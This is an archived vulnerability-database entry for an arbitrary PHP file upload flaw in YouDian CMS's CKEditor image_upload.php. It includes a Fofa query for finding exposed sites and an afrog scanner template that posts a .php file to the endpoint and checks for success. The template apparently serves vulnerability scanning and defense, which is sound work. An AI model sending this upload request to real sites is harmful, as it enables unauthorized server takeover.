---
title: 'youdian-cms-ckeditor-fileupload: YouDianCMS 友点系统 CKEditor 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: YouDian CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youdian-cms-ckeditor-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/-TfZJRniBypnpCSdf0-sMCcBH0TBTh-Toa45kcjAyRYFym0rrXo9uflLx4Lae2vsAbdv1RT0o3w73qunuUpzsaUrPUaCc1oMQdZWrb2yGixvwtdR14O_OeyPkeq7WTuOBqV5OaeiH9P5H7c
references:
- https://wiki.shikangsi.com/post/share/30c24c77-42e6-4a0c-b60b-e02d09dc325b
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8F%8B%E7%82%B9%E5%BB%BA%E7%AB%99%E7%B3%BB%E7%BB%9F/%E5%8F%8B%E7%82%B9%E5%BB%BA%E7%AB%99%E7%B3%BB%E7%BB%9Fimage_upload.php%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/163716.html
- https://blog.csdn.net/qq_36334672/article/details/137110982
- https://cn-sec.com/archives/2945139.html
- https://avd.aliyun.com/detail?id=AVD-2024-7329
- https://cn-sec.com/archives/2529376.html
- https://vuldb.com/vuln/273252
- https://access.redhat.com/security/cve/cve-2024-7329
- https://github.com/advisories/GHSA-hm22-52r8-h92c
---

# youdian-cms-ckeditor-fileupload: YouDianCMS 友点系统 CKEditor 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-TfZJRniBypnpCSdf0-sMCcBH0TBTh-Toa45kcjAyRYFym0rrXo9uflLx4Lae2vsAbdv1RT0o3w73qunuUpzsaUrPUaCc1oMQdZWrb2yGixvwtdR14O_OeyPkeq7WTuOBqV5OaeiH9P5H7c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YouDian CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

友点CMS存在任意文件上传漏洞，攻击者通过漏洞可以上传恶意文件，获取服务器权限。Fofa: app="友点建站-CMS" && product="友点建站-CMS"

## PoC

```yaml
id: youdian-cms-ckeditor-fileupload

info:
  name: YouDianCMS 友点系统 CKEditor 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    友点CMS存在任意文件上传漏洞，攻击者通过漏洞可以上传恶意文件，获取服务器权限。
    Fofa: app="友点建站-CMS" && product="友点建站-CMS"
  reference:
    - https://mp.weixin.qq.com/s/oiNffCThHJsfLhePlZjTBA
  tags: youdian,ckeditor
  created: 2024/02/26

set:
  filename: randomInt(100000, 999999)
  randbody: randomLowercase(16)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /Public/ckeditor/plugins/multiimage/dialogs/image_upload.php
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"files\";filename=\"{{filename}}.php\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200 && response.body.bcontains(b'"result":"200"') && response.body.bcontains(b'"msg":')
expression: r0()
```

独立文件：[`pocs/2025/2025_youdian-cms-ckeditor-fileupload-youdiancms-友点系统-ckeditor-任意文件上传.yaml`](../../pocs/2025/2025_youdian-cms-ckeditor-fileupload-youdiancms-友点系统-ckeditor-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/youdian-cms-ckeditor-fileupload.yaml
- https://wiki.shikangsi.com/post/share/30c24c77-42e6-4a0c-b60b-e02d09dc325b
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8F%8B%E7%82%B9%E5%BB%BA%E7%AB%99%E7%B3%BB%E7%BB%9F/%E5%8F%8B%E7%82%B9%E5%BB%BA%E7%AB%99%E7%B3%BB%E7%BB%9Fimage_upload.php%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ctfiot.com/163716.html
- https://blog.csdn.net/qq_36334672/article/details/137110982
- https://cn-sec.com/archives/2945139.html
- https://avd.aliyun.com/detail?id=AVD-2024-7329
- https://cn-sec.com/archives/2529376.html
- https://vuldb.com/vuln/273252
- https://access.redhat.com/security/cve/cve-2024-7329
- https://github.com/advisories/GHSA-hm22-52r8-h92c
